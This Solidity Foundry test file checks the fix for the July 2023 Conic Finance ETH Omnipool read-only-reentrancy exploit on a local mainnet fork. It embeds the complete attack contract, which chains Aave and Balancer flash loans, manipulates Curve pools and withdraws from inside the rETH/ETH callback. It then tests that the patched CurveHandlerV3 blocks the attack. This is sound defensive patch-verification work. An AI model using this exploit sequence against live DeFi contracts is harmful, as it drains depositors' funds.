// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Conic Finance ETH Omnipool exploit (July 21, 2023).
//
// Root cause (Conic's post-mortem): ConicEthPool.withdraw() ends with a read-only-reentrancy
// check that asks CurveHandlerV3.reentrancyCheck(pool) about every Curve pool. That function
// returned early unless the registry listed the pool with the 0xEeee native-ETH placeholder.
// The Curve v2 rETH/ETH and cbETH/ETH pools list WETH instead, so their reentrancy lock was
// never probed, and the attacker could call withdraw() from inside rETH/ETH's
// remove_liquidity(use_eth=true) ETH callback, while the pool's balances and D were half
// updated and Conic's oracle overpriced the pool's LP token.
//
// The fix (patch/fix.diff): delete `if (!_isETH(_curvePool)) return;` so every pool's lock is
// probed. This is the reentrancyCheck() of Conic's relaunched CurveHandler.
//
// patch/runtime/<address>.hex is patch/src/CurveHandlerV3.sol compiled with the settings that
// reproduce the on-chain CurveHandlerV3 bytecode, with the on-chain `controller` immutable
// carried over (the procedure of crypto-training's build-poc-patch.mjs).
//
// Run: _shared/run_poc.sh 2023-07-Conic_exp2 --match-path test/Conic_exp2_patch.sol -vv

interface IConicP {
    function deposit(uint256 underlyingAmount, uint256 minLpReceived, bool stake) external returns (uint256);
    function handleDepeggedCurvePool(address curvePool_) external;
    function withdraw(uint256 conicLpAmount, uint256 minUnderlyingReceived) external returns (uint256);
    function totalUnderlying() external view returns (uint256);
}

interface ICurveHandlerV3P {
    function reentrancyCheck(address curvePool) external;
}

IWETH constant WETH_TOKEN = IWETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
IERC20 constant rETH = IERC20(0xae78736Cd615f374D3085123A210448E74Fc6393);
IERC20 constant stETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
IERC20 constant cbETH = IERC20(0xBe9895146f7AF43049ca1c1AE358B0541Ea49704);
IERC20 constant steCRV = IERC20(0x06325440D014e39736583c165C2963BA99fAf14E);
IERC20 constant cbETH_ETHf = IERC20(0x5b6C539b224014A09B3388e51CaAA8e354c959C8);
IERC20 constant rETH_ETHf = IERC20(0x6c38cE8984a890F5e46e6dF6117C26b3F1EcfC9C);
IERC20 constant cncETH = IERC20(0x3565A68666FD3A6361F06f84637E805b727b4A47);
IBalancerVault constant BalancerVault = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IAaveFlashloan constant AaveV2 = IAaveFlashloan(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
IAaveFlashloan constant AaveV3 = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
IConicP constant ConicPool = IConicP(0xBb787d6243a8D450659E09ea6fD82F1C859691e9);
address constant lidoPool = 0xDC24316b9AE028F1497c275EB9192a3Ea0f67022;
address constant vyperContract1 = 0x0f3159811670c117c372428D4E69AC32325e4D0F; // Curve rETH/ETH (v2)
address constant vyperContract2 = 0x5FAE7E604FC3e24fd43A72867ceBaC94c65b404A; // Curve cbETH/ETH (v2)
address constant CURVE_HANDLER_V3 = 0xD775ae26F89bcd89e66485324D8830c0EF1e8B6c;
address constant CURVE_V2_IMPL = 0xa85461AFc2DEEC01bDA23b5cd267d51F765fba10; // behind rETH/ETH and cbETH/ETH
uint256 constant CURVE_V2_IMPL_CODESIZE = 23_818; // eth_getCode length at the fork block

/// The attack of test/Conic_exp2.sol (ConicFinanceTest.testExploit and its callbacks),
/// unchanged apart from logging, moved into its own contract so it runs against both versions.
contract ConicExp2Attacker {
    function run() external {
        WETH_TOKEN.approve(vyperContract1, type(uint256).max);
        rETH.approve(vyperContract1, type(uint256).max);
        WETH_TOKEN.approve(lidoPool, type(uint256).max);
        stETH.approve(lidoPool, type(uint256).max);
        WETH_TOKEN.approve(vyperContract2, type(uint256).max);
        cbETH.approve(vyperContract2, type(uint256).max);
        WETH_TOKEN.approve(address(ConicPool), type(uint256).max);
        cbETH.approve(address(AaveV3), type(uint256).max);
        stETH.approve(address(AaveV2), type(uint256).max);

        address[] memory assets = new address[](1);
        assets[0] = address(stETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 20_000 * 1e18;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;

        AaveV2.flashLoan(address(this), assets, amounts, modes, address(this), bytes(""), 0);
        exchangeVyper(vyperContract2, cbETH.balanceOf(address(this)), 1, 0);
        exchangeLidoStETH();
        exchangeVyper(vyperContract1, rETH.balanceOf(address(this)), 1, 0);
        WETH_TOKEN.withdraw(WETH_TOKEN.balanceOf(address(this)));
    }

    function executeOperation(
        address[] memory,
        uint256[] memory,
        uint256[] memory,
        address,
        bytes memory
    ) external returns (bool) {
        AaveV3.flashLoanSimple(address(this), address(cbETH), 850e18, bytes(""), 0);
        return true;
    }

    function executeOperation(address, uint256, uint256, address, bytes memory) external returns (bool) {
        address[] memory tokens = new address[](3);
        tokens[0] = address(rETH);
        tokens[1] = address(cbETH);
        tokens[2] = address(WETH_TOKEN);
        uint256[] memory amounts = new uint256[](3);
        amounts[0] = 20_550 * 1e18;
        amounts[1] = 3000 * 1e18;
        amounts[2] = 28_504_200 * 1e15;
        BalancerVault.flashLoan(address(this), tokens, amounts, bytes(""));
        return true;
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        for (uint256 i; i < 7; i++) {
            depositAndExchange(121e18, 1, 0);
        }
        WETH_TOKEN.withdraw(20_000 * 1e18);
        addLiquidityToLido();
        removeLiquidityFromLido();
        WETH_TOKEN.withdraw(WETH_TOKEN.balanceOf(address(this)) - 4200 * 1e15);
        interactWithVyperContract2();
        interactWithVyperContract1();
        exchangeVyper(vyperContract2, 850e18, 0, 1);
        ConicPool.withdraw(cncETH.balanceOf(address(this)), 0);
        WETH_TOKEN.deposit{value: address(this).balance}();
        exchangeVyper(vyperContract1, 1100 * 1e18, 0, 1);
        WETH_TOKEN.withdraw(300e18);
        exchangeLidoWETH();
        // Repay flashloan
        rETH.transfer(address(BalancerVault), 20_550 * 1e18);
        cbETH.transfer(address(BalancerVault), 3000 * 1e18);
        WETH_TOKEN.transfer(address(BalancerVault), 28_504_200 * 1e15);
    }

    receive() external payable {
        if (msg.sender == lidoPool && msg.value > 20_000 * 1e18) {
            ConicPool.handleDepeggedCurvePool(lidoPool);
        } else if (msg.sender == vyperContract2) {
            ConicPool.handleDepeggedCurvePool(vyperContract2);
        } else if (msg.sender == vyperContract1) {
            // Exploit: withdraw from inside rETH/ETH's remove_liquidity ETH callback
            ConicPool.withdraw(6_292_026 * 1e15, 0);
        }
    }

    function depositAndExchange(uint256 dx, uint256 i, uint256 j) internal {
        ConicPool.deposit(1214 * 1e18, 0, false);
        exchangeVyper(vyperContract2, dx, i, j);
        exchangeVyper(vyperContract1, dx, i, j);
    }

    function exchangeVyper(address contractAddr, uint256 dx, uint256 i, uint256 j) internal {
        (bool success,) =
            contractAddr.call(abi.encodeWithSelector(bytes4(0xce7d6503), i, j, dx, 0, false, address(this)));
        require(success, "Exchange Vyper not successful");
    }

    function exchangeLidoWETH() internal {
        (bool success,) = lidoPool.call{value: 300 ether}(abi.encodeWithSelector(bytes4(0x3df02124), 0, 1, 300e18, 0));
        require(success, "Exchange Lido not successful");
    }

    function exchangeLidoStETH() internal {
        (bool success,) =
            lidoPool.call(abi.encodeWithSelector(bytes4(0x3df02124), 1, 0, stETH.balanceOf(address(this)), 0));
        require(success, "Exchange Lido not successful");
    }

    function addLiquidityToLido() internal {
        (bool success,) = lidoPool.call{value: 20_000 ether}(
            abi.encodeWithSelector(bytes4(0x0b4c7e4d), [20_000 * 1e18, stETH.balanceOf(address(this))], 0)
        );
        require(success, "Add liquidity to Lido not successful");
    }

    function addLiquidityToVyperContract(address vyperContract, uint256 amount1, uint256 amount2) internal {
        (bool success,) =
            vyperContract.call(abi.encodeWithSelector(bytes4(0x7328333b), [amount1, amount2], 0, false, address(this)));
        require(success, "Add liquidity to Vyper contract not successful");
    }

    function removeLiquidityFromLido() internal {
        (bool success,) =
            lidoPool.call(abi.encodeWithSelector(bytes4(0x5b36389c), steCRV.balanceOf(address(this)), [0, 0]));
        require(success, "Remove liquidity from Lido not successful");
    }

    function removeLiquidityFromVyperContract(address vyperContract, uint256 amount) internal {
        (bool success,) =
            vyperContract.call(abi.encodeWithSelector(bytes4(0x1808e84a), amount, [0, 0], true, address(this)));
        require(success, "Remove liquidity from Vyper contract not successful");
    }

    function interactWithVyperContract2() internal {
        exchangeVyper(vyperContract2, cbETH.balanceOf(address(this)), 1, 0);
        addLiquidityToVyperContract(vyperContract2, 1800 * 1e15, 0);
        removeLiquidityFromVyperContract(vyperContract2, cbETH_ETHf.balanceOf(address(this)));
        exchangeVyper(vyperContract2, WETH_TOKEN.balanceOf(address(this)) - 10e18, 0, 1);
    }

    function interactWithVyperContract1() internal {
        exchangeVyper(vyperContract1, rETH.balanceOf(address(this)), 1, 0);
        addLiquidityToVyperContract(vyperContract1, 2400 * 1e15, 0);
        removeLiquidityFromVyperContract(vyperContract1, rETH_ETHf.balanceOf(address(this)));
        exchangeVyper(vyperContract1, 3_425_879_111_748_706_429_367, 0, 1);
    }
}

/// Asks CurveHandlerV3.reentrancyCheck(rETH/ETH) from inside the pool's remove_liquidity
/// ETH callback - the exact spot where the exploit re-enters Conic - and records the answer.
contract CallbackProbe {
    bool public inCallback;
    bool public checkReverted;
    string public revertReason;

    function run() external {
        WETH_TOKEN.deposit{value: 10 ether}();
        WETH_TOKEN.approve(vyperContract1, type(uint256).max);
        (bool ok,) =
            vyperContract1.call(abi.encodeWithSelector(bytes4(0x7328333b), [uint256(10 ether), 0], 0, false, address(this)));
        require(ok, "add_liquidity failed");
        inCallback = true;
        (ok,) = vyperContract1.call(
            abi.encodeWithSelector(bytes4(0x1808e84a), rETH_ETHf.balanceOf(address(this)), [uint256(0), 0], true, address(this))
        );
        require(ok, "remove_liquidity failed");
        inCallback = false;
    }

    receive() external payable {
        if (!inCallback || msg.sender != vyperContract1) return;
        try ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(vyperContract1) {
            checkReverted = false;
        } catch Error(string memory reason) {
            checkReverted = true;
            revertReason = reason;
        }
    }
}

contract ConicExp2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd775ae26f89bcd89e66485324d8830c0ef1e8b6c.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_740_954);
        vm.label(address(ConicPool), "ConicEthPool");
        vm.label(CURVE_HANDLER_V3, "CurveHandlerV3");
        vm.label(vyperContract1, "Curve rETH/ETH");
        vm.label(vyperContract2, "Curve cbETH/ETH");
        vm.label(lidoPool, "Curve stETH/ETH");
        _repairCurveV2Impl();
    }

    /// anvil_state.json stores the Curve v2 CryptoSwap implementation behind rETH/ETH and
    /// cbETH/ETH with trailing zero bytes past its real code (an anvil dump artefact: 23,839
    /// bytes instead of 23,818). That Vyper code reads its WETH20 immutable from the end of its
    /// own code, so the padding breaks it and every offline run (the original testExploit
    /// included) reverts with "pool is not balanced". Cut the code back to its on-chain length,
    /// the same correction the site's Playground bundle carries in codeOverrides. Nothing else changes.
    function _repairCurveV2Impl() internal {
        bytes memory code = CURVE_V2_IMPL.code;
        if (code.length > CURVE_V2_IMPL_CODESIZE) {
            assembly {
                mstore(code, CURVE_V2_IMPL_CODESIZE)
            }
            vm.etch(CURVE_V2_IMPL, code);
        }
    }

    function _applyPatch() internal {
        vm.etch(CURVE_HANDLER_V3, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original CurveHandlerV3 the attack drains the Omnipool.
    function test_vulnerable_reentrantWithdrawDrainsOmnipool() public {
        uint256 underlyingBefore = ConicPool.totalUnderlying();
        uint256 supplyBefore = cncETH.totalSupply();
        ConicExp2Attacker attacker = new ConicExp2Attacker();
        attacker.run();

        uint256 underlyingAfter = ConicPool.totalUnderlying();
        emit log_named_decimal_uint("vulnerable: attacker ETH profit", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: Omnipool totalUnderlying before", underlyingBefore, 18);
        emit log_named_decimal_uint("vulnerable: Omnipool totalUnderlying after", underlyingAfter, 18);
        emit log_named_decimal_uint("vulnerable: cncETH supply before", supplyBefore, 18);
        emit log_named_decimal_uint("vulnerable: cncETH supply after", cncETH.totalSupply(), 18);
        assertGt(address(attacker).balance, 1700 ether, "attacker keeps > 1,700 ETH");
        assertEq(cncETH.totalSupply(), supplyBefore, "attacker redeemed every cncETH it minted");
        assertLt(underlyingAfter + 1000 ether, underlyingBefore, "the remaining cncETH holders lost > 1,000 WETH of backing");
    }

    /// Control: on the original code the check skips the WETH-listed rETH/ETH pool even inside its callback.
    function test_vulnerable_reentrancyCheckSkipsRethPool() public {
        CallbackProbe probe = new CallbackProbe();
        vm.deal(address(probe), 10 ether);
        probe.run();
        assertFalse(probe.checkReverted(), "original reentrancyCheck returns early for rETH/ETH");
    }

    /// Patched: the same attack reverts; the Omnipool and its depositors keep everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 underlyingBefore = ConicPool.totalUnderlying();
        uint256 supplyBefore = cncETH.totalSupply();
        ConicExp2Attacker attacker = new ConicExp2Attacker();

        // CurveHandler reverts with "CurveHandler: reentrant call" inside rETH/ETH's ETH callback;
        // the attack's own low-level-call wrapper (unchanged from the PoC) re-throws it with its message.
        vm.expectRevert(bytes("Remove liquidity from Vyper contract not successful"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: Omnipool totalUnderlying", ConicPool.totalUnderlying(), 18);
        assertEq(address(attacker).balance, 0, "no profit");
        assertEq(ConicPool.totalUnderlying(), underlyingBefore, "Omnipool backing unchanged");
        assertEq(cncETH.totalSupply(), supplyBefore, "cncETH supply unchanged");
    }

    /// Patched: inside the rETH/ETH callback the check now reverts - this is where the attack stops.
    function test_patched_reentrancyCheckRejectsCallInsideRethCallback() public {
        _applyPatch();
        CallbackProbe probe = new CallbackProbe();
        vm.deal(address(probe), 10 ether);
        probe.run();
        assertTrue(probe.checkReverted(), "patched reentrancyCheck probes rETH/ETH");
        assertEq(probe.revertReason(), "CurveHandler: reentrant call");
        // Outside any callback the same check passes for every Omnipool pool.
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(vyperContract1);
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(vyperContract2);
        ICurveHandlerV3P(CURVE_HANDLER_V3).reentrancyCheck(lidoPool);
    }

    /// Patched: an honest deposit and withdrawal still work (both run reentrancyCheck on all pools).
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(WETH_TOKEN), user, 100 ether);
        vm.startPrank(user);
        WETH_TOKEN.approve(address(ConicPool), type(uint256).max);
        uint256 minted = ConicPool.deposit(100 ether, 0, false);
        assertEq(cncETH.balanceOf(user), minted);
        uint256 back = ConicPool.withdraw(minted, 0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: cncETH minted for 100 WETH", minted, 18);
        emit log_named_decimal_uint("patched: WETH back on withdraw", back, 18);
        assertGt(minted, 0);
        assertEq(WETH_TOKEN.balanceOf(user), back);
        assertGt(back, 99 ether, "honest round trip returns > 99 WETH");
        assertLe(back, 100 ether);
    }
}
